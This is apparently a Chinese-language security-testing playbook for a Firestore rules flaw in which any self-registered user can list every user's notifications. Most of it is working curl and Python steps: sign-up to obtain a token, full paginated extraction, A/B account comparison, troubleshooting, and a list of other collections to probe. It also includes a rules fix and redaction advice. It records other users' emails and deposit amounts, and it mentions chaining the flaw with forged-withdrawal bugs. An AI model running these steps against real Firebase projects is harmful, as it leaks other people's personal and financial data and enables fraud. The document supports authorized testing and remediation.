# Firestore 规则：只校验「已登录」不校验「数据属于谁」
## —— 任意自助注册用户 list 全站 system_notifications

## 0. 一句话
Firebase 项目的 `system_notifications` 集合，安全规则写成了
`allow read: if request.auth != null;` —— **认证通过即全量可读**，没有
`request.auth.uid == resource.data.targetUserId` 这类资源级条件。
于是任意自助注册的普通账号（`role=client`、邮箱未验证）一次 `pageSize=100`
就能拉走全站通知：其他用户的真实邮箱、充值/提现金额与审批状态。

匿名访问同一集合/单文档是 403，证明**不是公开读，而是认证有、授权无**。

- 入口：`https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/system_notifications`
- 同类易中招集合：`notifications`、`messages`、`orders`、`withdrawals`、`deposits`、
  `kyc_documents`、`user_private` —— 凡是「按 uid 存但规则只写 auth != null」的都试。

## 1. 前置条件
- 目标 Firebase 项目开启自助注册（`accounts:signUp` 或 `signInWithPassword` 可用）；
- 从目标公开前端取 `projectId` 与 web `apiKey`：
  - `GET https://<target>/__/firebase/init.json`
  - 或抓主 bundle，`grep -o 'apiKey[^,]*\|projectId[^,]*'`
  - 或看 `__/firebase/init.js`、`firebase-messaging-sw.js`
- 任意普通账号即可，**不需要管理员 role**；
- 若目标前置 Cloudflare，`firestore.googleapis.com` / `identitytoolkit.googleapis.com`
  通常不走 CF，直接 curl 即可（必要时加 `--noproxy '*'` 排除本机代理干扰）。

## 2. 拿一个普通身份的 idToken
```bash
KEY='<FIREBASE_WEB_API_KEY>'
EMAIL="probe.$(date +%s)@example.com"

curl -s "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"<强口令>\",\"returnSecureToken\":true}"
```
命中回显（截断）：
```json
{"kind":"identitytoolkit#SignupNewUserResponse",
 "localId":"<uid>","email":"probe...@example.com","idToken":"eyJhbGciOi...","expiresIn":"3600"}
```
已有账号则换 `accounts:signInWithPassword`，body 同为 `email/password`。
`idToken` 有效期 1 小时（`expiresIn=3600`），过期重登即可。

## 3. 访问控制验证读（核心一步）
```bash
PID='<PROJECT_ID>'; IDT='<idToken>'
curl -s -o resp.json -w '%{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $IDT" \
  "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/system_notifications?pageSize=100"
```
命中形态（HTTP 200，本次实测 89,390 字节 / 97 文档）：
```json
{"documents":[
 {"name":"projects/<PID>/databases/(default)/documents/system_notifications/<docId>",
  "fields":{
    "targetUserId":{"stringValue":"<他人uid或邮箱>"},
    "title":{"stringValue":"✅ Deposit Approved"},
    "message":{"stringValue":"Your deposit of 500 USDT (Ethereum (ERC-20)) has been approved and added to your balance. Happy trading!"},
    "createdAt":{"timestampValue":"…"}}},
 …
]}
```
翻页（确认是否全量）：
```bash
TOK=''
while :; do
  curl -s -H "Authorization: Bearer $IDT" \
    "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/system_notifications?pageSize=100${TOK:+&pageToken=$TOK}" \
    -o page.json
  python3 -c 'import json;d=json.load(open("page.json"));print(len(d.get("documents",[])))'
  TOK=$(python3 -c 'import json;print(json.load(open("page.json")).get("nextPageToken",""))')
  [ -z "$TOK" ] && break
done
```

## 4. 双号 A/B 对照（最硬的证明，别省）
用两个互不相干的自助注册账号 A、B，各自拿 idToken 打**同一个 URL**：

```bash
curl -s -o a.json -w 'A %{http_code} %{size_download}\n' -H "Authorization: Bearer $IDT_A" "$URL"
curl -s -o b.json -w 'B %{http_code} %{size_download}\n' -H "Authorization: Bearer $IDT_B" "$URL"
cmp a.json b.json && echo "IDENTICAL"
```
本次实测：A、B 均 `200`、同为 **89,390 字节 / 97 文档、逐字节一致**
→ 服务端完全没有按 token 里的 uid 过滤，两个账号看到的是同一份全站数据。

两个坑，别在这里浪费时间：
- **B 自己在集合里 0 条文档**时，做不了「B 读 A 某条已知文档」的字面单文档对照；
  此时「A/B 全量响应完全一致 + 匿名 403」已经足够立证。
- **该集合的写操作（POST/PATCH/DELETE）带普通 token 返回 403**，
  所以也别试图「先用 B 自建一条通知，再让 A 读」来造对照。

## 5. 客户端过滤的旁证：管理端 UI 用 role=client 也能渲染
浏览器端以 B（`role=client`，非管理员）打开管理界面
`/admin?validate control=true`，页面正常渲染出 **「RECENT BROADCASTS 50 Total」**，
且 50/50 条与导出的通知数据一致。
说明：管理端展示的就是同一个未过滤集合，**按用户过滤只发生在客户端 JavaScript 里**，
服务端没有做任何归属校验（本例证据见 i6675 reconciliation_evidence.md）。

## 6. 统计与判据（怎么算实锤）
```python
# 汇总：文档数 / distinct targetUserId / 自己的 uid 命中数 / 是否含真实邮箱
import json, re
d = json.load(open('resp.json'))
docs = d.get('documents', [])
targets = [x['fields'].get('targetUserId', {}).get('stringValue', '') for x in docs]
mine = '<自己的 uid>'
print('docs=%d distinct=%d mine_hits=%d' % (len(docs), len(set(targets)), targets.count(mine)))
print('emails=', len([t for t in set(targets) if re.match(r'^[^@]+@[^@]+\.[^@]+$', t)]))
```
判据四条：
1. HTTP 200，`documents` 非空且字段完整（`targetUserId`/`title`/`message`）；
2. **`targetUserId` 不是自己的 uid**，且本账号在该集合中 0 条
   —— 证明这些不是「发给我自己的通知」；
3. 内容含他人 PII/资金事实（真实邮箱、提现金额、充值币种、审批结果）；
4. 匿名对照 403 PERMISSION_DENIED，同 token 读自己 `users/<uid>` 200
   —— 同时排除「公开读」与「整体规则坏了」两种误判。

## 7. 反向对照（必须做，别省）
```bash
# 7.1 匿名读 list → 期望 403
curl -s -o /dev/null -w '%{http_code}\n' \
  "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/system_notifications?key=$KEY"

# 7.2 匿名读单文档 → 期望 403
curl -s -o /dev/null -w '%{http_code}\n' \
  "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/system_notifications/<docId>?key=$KEY"

# 7.3 阳性对照：同 token 读自己的 user 文档 → 期望 200
curl -s -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $IDT" \
  "https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/users/<自己uid>"
```
403 错误体形如：
```json
{"error":{"code":403,"message":"Missing or insufficient permissions.","status":"PERMISSION_DENIED"}}
```

## 8. 失败时常见原因
- **400 `API key not valid`**：KEY 取错（拿到了 messagingSenderId 或老的 v1 key）。
  重新从 `/__/firebase/init.json` 的 `apiKey` 字段取。
- **403 PERMISSION_DENIED（带 token 也是 403）**：
  ① 规则确实做了 `request.auth.uid == resource.data.xxx` 过滤 → 本路线不通，记 negative；
  ② 用了 `request.auth.token.role == 'admin'` 之类条件 → 换个集合/单文档再试；
  ③ 数据库不是 `(default)`（多库项目）→ 换 database id。
- **404 `NOT_FOUND` / 空 `{}`**：项目 id 写错，或集合名不是 `system_notifications`。
  集合名从主 bundle 的 `collection("...")` 里 grep，别猜。
- **200 但 `documents` 为空**：规则放行但集合是空的（或分页 token 用法错）。
  不能据此判「没有洞」，要先用已知存在的文档 id / 自己写入一条对照。
- **`identitytoolkit` 400 `EMAIL_EXISTS`**：换邮箱后缀或用 `signInWithPassword`。
- **注册被关（`ADMIN_ONLY_OPERATION`/`OPERATION_NOT_ALLOWED`）**：
  改走登录页自助注册，或找站内已有的低权限测试账号。
- **请求被本机代理改写成代理页**：加 `--noproxy '*'`。

## 9. 影响面
- 跨用户 PII：真实注册邮箱、uid（本次 97 条文档覆盖 27 个 targetUserId，含 6 个真实邮箱）；
- 资金事实：充值/提现的币种、金额、审批状态（Approved/Rejected），
  可用于社工、仿冒客服诈骗、以及「谁有钱」的目标筛选；
- 与同站 Firestore 其他规则缺陷（自增 balance、直插 withdrawals 提现单）组合，
  可从「读他人流水」升级到「挑肥单 + 伪造入账记录」的完整链路。

## 10. 修复要点（写报告用）
```javascript
match /system_notifications/{docId} {
  allow read: if request.auth != null
              && resource.data.targetUserId == request.auth.uid;   // 资源级条件
  allow list: if request.auth != null
              && resource.data.targetUserId == request.auth.uid;   // list 也要显式约束
  allow write: if false;   // 一律走 Cloud Functions 服务端写
}
```
注意 `list` 与 `get` 要分别写；只写 `get` 时 `list` 仍可能被放行。
更稳的做法是把「查自己的通知」收进 Cloud Functions，客户端不直连该集合。
另外不要把邮箱当 `targetUserId`（本项目就混用了 uid 与邮箱两种主键）。

## 11. 测试纪律
- 只读；不做任何 PATCH/DELETE（Firestore 写操作会留痕并污染业务数据）；
- 文档数量统计到「能证明全量」即可，不要逐条导出正文；
- 落盘与汇报前把邮箱、uid、金额明细脱敏成 `<REDACTED>`，只保留
  「97 文档 / 27 个 targetUserId / 6 个真实邮箱 / 本人 0 条」这类聚合证据。